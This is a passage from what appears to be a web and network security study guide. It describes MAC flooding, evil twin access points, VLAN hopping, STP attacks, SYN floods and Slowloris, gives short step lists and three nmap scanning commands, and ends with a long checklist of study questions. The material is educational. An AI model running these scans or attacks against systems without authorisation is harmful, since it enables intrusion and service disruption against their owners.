| **Logging & Monitoring** | Detect and respond to attacks |
| **Patch Management** | Keep frameworks and dependencies updated |

---

### What Should NOT Be Logged?

**Never log:**

- Passwords
- Credit card numbers
- Personally identifiable information (PII)
- Session tokens
- Encryption keys
- Authentication tokens

---

## SECTION 14: NETWORK-LEVEL WEB ATTACKS (EXPANDED)

### What Is MAC Flooding?

**MAC Flooding** floods a network switch with fake Media Access Control (MAC) addresses to overflow the Content Addressable Memory (CAM) table.

**Attack Process:**

1. Send thousands of spoofed MAC addresses to switch
2. CAM table fills and can no longer store mappings
3. Switch enters failover mode
4. Switch broadcasts traffic to all ports (becomes hub)
5. Attacker can now sniff all network traffic

---

### What Is CAM (Content Addressable Memory) Table Attack?

**CAM table attacks** target the MAC-to-port mapping stored in switches.

**By flooding the table:**
- Switch's CAM overflows
- Switch cannot forward intelligently
- Broadcast domain expands (security issue)

---

### What Is Port Scanning?

**Port scanning** identifies open ports and running services on target systems.

**Common Port Scanning Tools:**

```bash
nmap -sV target.com          # Service version detection
nmap -p 1-65535 target.com  # Scan all ports
nmap -sU target.com          # UDP scan
```

---

### What Is Rogue Access Point?

**Rogue Access Point (AP)** is an unauthorized wireless access point deployed by attackers to capture traffic.

**Attack Method:**

1. Deploy AP with attractive SSID
2. Victims connect thinking it's legitimate
3. Attacker performs Man-in-the-Middle (MITM) attacks
4. Captures credentials and sensitive data

---

### What Is Evil Twin Attack?

**Evil Twin** is a rogue access point that mimics a legitimate network's SSID and security configuration.

**Attack Steps:**

1. Monitor legitimate network (BSSID, SSID, channel)
2. Create rogue AP with same SSID
3. Broadcast stronger signal to force disconnections
4. Users reconnect to attacker's AP
5. Attacker intercepts all traffic

---

### What Is VLAN Hopping?

**VLAN Hopping** allows attackers to escape one VLAN and access another VLAN's resources.

**Attack Methods:**

| Method | Description |
|--------|-------------|
| **DTP Negotiation** | Exploit Dynamic Trunking Protocol to negotiate trunk |
| **Native VLAN Bypass** | Send untagged frames on native VLAN |
| **Double Tagging** | Embed inner tag to reach different VLAN |

---

### What Is Dynamic Trunking Protocol (DTP)?

**DTP** allows switches to automatically negotiate trunk status and VLAN membership.

**Security Issue:** If enabled on access ports, attackers can force trunk negotiation to access multiple VLANs.

---

### What Is Spanning Tree Protocol (STP)?

**STP (Spanning Tree Protocol)** prevents loops in switched networks by electing a root bridge.

**STP Attacks:**

| Attack | Description |
|--------|-------------|
| **BPDU Injection** | Send Bridge Protocol Data Unit (BPDU) frames to become root bridge |
| **Root Bridge Takeover** | Lower priority/cost to be elected as root |
| **Topology Flooding** | Discover network structure |
| **Traffic Interception** | Redirect traffic through attacker's device |

---

### What Is Link Layer Discovery Protocol (LLDP)?

**LLDP** allows network devices to announce themselves and their capabilities.

**LLDP Attacks:**

| Attack | Description |
|--------|-------------|
| **Device Impersonation** | Announce false device information |
| **Critical Infrastructure Spoofing** | Claim to be critical infrastructure device |
| **Information Gathering** | Extract network topology details |

---

### What Is Packet Fragmentation Attack?

**Packet Fragmentation** splits data across multiple packets in ways that confuse security controls.

**Result:** Bypass firewalls, IDS/IPS systems, or access controls.

---

### What Is SYN Flood Attack?

**SYN Flood** sends numerous TCP SYN packets without completing the three-way handshake, exhausting server resources.

**Attack Impact:**

- Server connection queue fills up
- Legitimate connections rejected
- Denial of Service (DoS)

---

### What Is Slowloris Attack?

**Slowloris** sends HTTP requests very slowly to exhaust server resources.

**Attack Process:**

1. Open connection to web server
2. Send HTTP request headers slowly (one per second)
3. Server keeps connection open waiting for complete request
4. Repeat with many connections
5. Server runs out of connections for legitimate users

---

## KEY TAKEAWAYS

- **HTTP vs HTTPS:** HTTP is unencrypted; HTTPS uses TLS encryption
- **Authentication vs Authorization:** Authentication verifies identity; authorization controls access
- **CORS:** Allows cross-origin requests; misconfiguration enables attacks
- **CSP:** Restricts script sources; can be bypassed with allowed domains
- **SQL Injection:** Malicious SQL code manipulates queries; use parameterized queries
- **XSS:** JavaScript injection; types are reflected, stored, and DOM-based
- **CSRF:** Forces authenticated users to perform actions; mitigated with tokens
- **SSRF:** Server makes unwanted requests to internal services
- **IDOR:** Access control bypass by modifying object identifiers
- **File Upload:** Validate file types and content, not just extensions
- **Insecure Deserialization:** Untrusted data can execute code
- **WAF:** Web Application Firewalls filter malicious requests; can be bypassed
- **Security Testing:** Use Burp Suite, automated scanners, and manual testing

---

## STUDY CHECKLIST - PART 4 WEB APPLICATION SECURITY

Use this checklist to verify your mastery of key concepts:

### Web Foundations
- [ ] What is the client-server model and how does it work?
- [ ] What is the difference between HTTP and HTTPS?
- [ ] What is Hypertext Transfer Protocol (HTTP) used for?
- [ ] What does HTTP Secure (HTTPS) add to HTTP?
- [ ] What is a Representational State Transfer (REST) API?
- [ ] What are the standard HTTP methods (GET, POST, PUT, DELETE)?
- [ ] What is the difference between idempotent and non-idempotent methods?
- [ ] What is an HTTP request and what does it contain?
- [ ] What are common HTTP request headers?
- [ ] What is an HTTP response and what does it contain?
- [ ] What are common HTTP response headers?

### Authentication & Authorization
- [ ] What is the difference between authentication and authorization?
- [ ] What is session management?
- [ ] What are cookies and what security flags should they have?
- [ ] What does the HttpOnly flag do on a cookie?
- [ ] What does the Secure flag do on a cookie?
- [ ] What does the SameSite flag do on a cookie?
- [ ] What is the Same-Origin Policy?
- [ ] What is Cross-Origin Resource Sharing (CORS)?
- [ ] What is a CORS preflight request?
- [ ] What does Access-Control-Allow-Origin do?
- [ ] What is Content Security Policy (CSP)?
- [ ] What are security headers and what do they do?

### SQL Injection
- [ ] What is SQL Injection and how does it work?
- [ ] What is authentication bypass via SQL injection?
- [ ] What is Union-based SQL injection?
- [ ] What is blind SQL injection (Boolean-based)?
- [ ] What is blind SQL injection (Time-based)?
- [ ] What is error-based SQL injection?
- [ ] What is second-order SQL injection?
- [ ] How do you extract data from a database via SQL injection?
- [ ] What special characters are dangerous in SQL?
- [ ] What are column enumeration techniques?

### NoSQL & Other Injection Attacks
- [ ] What is NoSQL injection and how does it differ from SQL injection?
- [ ] What is MongoDB injection?
- [ ] What are NoSQL operators ($ne, $gt, $regex)?
- [ ] What is LDAP injection?
- [ ] What is XXE (XML External Entity) injection?
- [ ] What is XXE out-of-band data extraction?
- [ ] What is the Billion Laughs attack (XXE DoS)?

### Authentication Vulnerabilities
- [ ] What are default credentials?
- [ ] What are weak password policies?
- [ ] What is account lockout and why is it important?
- [ ] What is session fixation?
- [ ] What are predictable session tokens?
- [ ] What is multi-factor authentication and why is it important?
- [ ] What is brute force attack?
- [ ] What is credential stuffing?
- [ ] What is insecure password reset?

### Cross-Site Scripting (XSS)
- [ ] What is Cross-Site Scripting (XSS)?
- [ ] What are the three types of XSS (reflected, stored, DOM-based)?
- [ ] What is the difference between reflected and stored XSS?
- [ ] What is DOM-based XSS?
- [ ] What are XSS payloads and how do they work?
- [ ] How can XSS be used to steal cookies?
- [ ] What is context-aware XSS and how does it differ by injection location?
- [ ] How do you bypass XSS filters?
- [ ] What is an XSS polyglot payload?

### Cross-Site Request Forgery (CSRF)
- [ ] What is Cross-Site Request Forgery (CSRF)?
- [ ] What are the requirements for a CSRF attack?
- [ ] How can CSRF be used to perform unauthorized actions?
- [ ] What is a CSRF token and how does it prevent attacks?
- [ ] What is the SameSite cookie flag and how does it prevent CSRF?
- [ ] How do you bypass CSRF protections?

### Access Control Attacks
- [ ] What is Insecure Direct Object Reference (IDOR)?
- [ ] How do you identify IDOR vulnerabilities?
- [ ] What is horizontal privilege escalation?
- [ ] What is vertical privilege escalation?
- [ ] How do you enumerate via IDOR?

### File & Directory Attacks
- [ ] What is directory traversal?
- [ ] What are directory traversal payloads?
- [ ] What is file upload vulnerability?
- [ ] What are web shell uploads?
- [ ] What is SVG XSS in file uploads?
- [ ] What is a polyglot file?
- [ ] How do you bypass file upload restrictions?
- [ ] What is Local File Inclusion (LFI)?
- [ ] What is Remote File Inclusion (RFI)?
- [ ] What are PHP wrappers and how are they exploited?
- [ ] What is the php:// wrapper?
- [ ] What is the file:// wrapper?
- [ ] What is the data:// wrapper?
- [ ] What is the filter:// wrapper?
- [ ] What is the expect:// wrapper?

### Command Injection
- [ ] What is command injection?
- [ ] What are command separators and how are they used?
- [ ] How do you bypass command injection filters?
- [ ] What is data exfiltration via command injection?
- [ ] How do you detect blind command injection?

### Server-Side Request Forgery (SSRF)
- [ ] What is Server-Side Request Forgery (SSRF)?
- [ ] What are common SSRF targets?
- [ ] How do you bypass SSRF filters?
- [ ] What is blind SSRF and how do you detect it?
- [ ] How do you exfiltrate data via SSRF?

### Template Injection
- [ ] What is Server-Side Template Injection (SSTI)?
- [ ] How do you detect template injection?
- [ ] What template engines are vulnerable?
- [ ] How do you exploit Jinja2 SSTI?
- [ ] What is Client-Side Template Injection?

### Race Conditions
- [ ] What is a race condition in web applications?
- [ ] What are common race condition targets?
- [ ] How do you exploit race conditions?
- [ ] What is a time-of-check vs time-of-use vulnerability?

### HTTP Request Smuggling & Injection
- [ ] What is HTTP Request Smuggling?
- [ ] What is CL.TE request smuggling?
- [ ] What is TE.CL request smuggling?
- [ ] What is CR-LF (Carriage Return Line Feed) injection?
- [ ] How can CR-LF be exploited in SMTP?
- [ ] What is SMTP smuggling over TLS?

### GraphQL & Advanced Web Vulnerabilities
- [ ] What is GraphQL vulnerability?
- [ ] What is introspection in GraphQL?
- [ ] What is excessive data exposure in GraphQL?
- [ ] What is alias attack in GraphQL?
- [ ] What is depth limiting bypass in GraphQL?
- [ ] What is session puzzling?
- [ ] How does session variable overloading work?

### Advanced WebSocket Security
- [ ] What are detailed WebSocket security issues?
- [ ] What is cross-site WebSocket hijacking?
- [ ] How do you test WebSockets?

### Network-Level Web Attacks
- [ ] What is MAC flooding?
- [ ] What is CAM table attack?
- [ ] What is port scanning?
- [ ] What is rogue access point?
- [ ] What is Evil Twin attack?
- [ ] What is VLAN hopping?
- [ ] What is DTP (Dynamic Trunking Protocol) exploitation?
- [ ] What are BPDU (Bridge Protocol Data Unit) messages?
- [ ] What is Spanning Tree Protocol (STP) attack?
- [ ] What is LLDP (Link Layer Discovery Protocol) attack?
- [ ] What is packet fragmentation attack?
- [ ] What is SYN flood attack?
- [ ] What is Slowloris attack?
- [ ] What is DHCP starvation?
- [ ] What is web cache poisoning?
- [ ] What is HTTP Parameter Pollution (HPP)?
- [ ] What is prototype pollution?
- [ ] What is insecure deserialization?
- [ ] What is WebSocket security?
- [ ] What is subdomain takeover?
- [ ] What are vulnerable subdomain services?
- [ ] What is clickjacking?
- [ ] What is business logic vulnerability?

### Web Fingerprinting & Reconnaissance
- [ ] What is banner grabbing?
- [ ] What is web application fingerprinting?
- [ ] What tools are used for fingerprinting?
- [ ] What is DNS reconnaissance?
- [ ] What are DNS record types?
- [ ] What is DNS security (DNSSEC, DoH, DoT)?
- [ ] What is hidden infrastructure discovery?
- [ ] How do you bypass CDN to find origin IP?

### Web Testing Tools
- [ ] What is Burp Suite and what are its main features?
- [ ] What does the Burp Proxy do?
- [ ] What does the Burp Repeater do?
- [ ] What does the Burp Intruder do?
- [ ] What does the Burp Comparer do?
- [ ] What are common web testing tools?
- [ ] What is Gobuster used for?
- [ ] What is FFUF used for?
- [ ] What is Nikto used for?
- [ ] What is sqlmap used for?
- [ ] What are security wordlists?
- [ ] What is parameter fuzzing?

### Web Content & Infrastructure
- [ ] What is a Content Delivery Network (CDN)?
- [ ] How does a CDN provide security?
- [ ] What is an open redirect vulnerability?
- [ ] What are interstitial pages?

### Browser & Protocol Attacks
- [ ] What are Bluetooth Low Energy (BLE) attacks?
- [ ] What is Browser-in-the-Browser (BitB)?
- [ ] What is prompt injection?
- [ ] What is MAC flooding?

### Secure Development
- [ ] What are web application security best practices?
- [ ] What is input validation?
- [ ] What is output encoding?
- [ ] What are parameterized queries?
- [ ] What principle should database accounts follow?
- [ ] What should never be logged?

### Network-Level Attacks
- [ ] What is Dynamic Trunking Protocol (DTP) exploitation?
- [ ] What is DHCP starvation?
- [ ] What is Slowloris attack?

---

**Total Study Questions:** 300+ concepts to master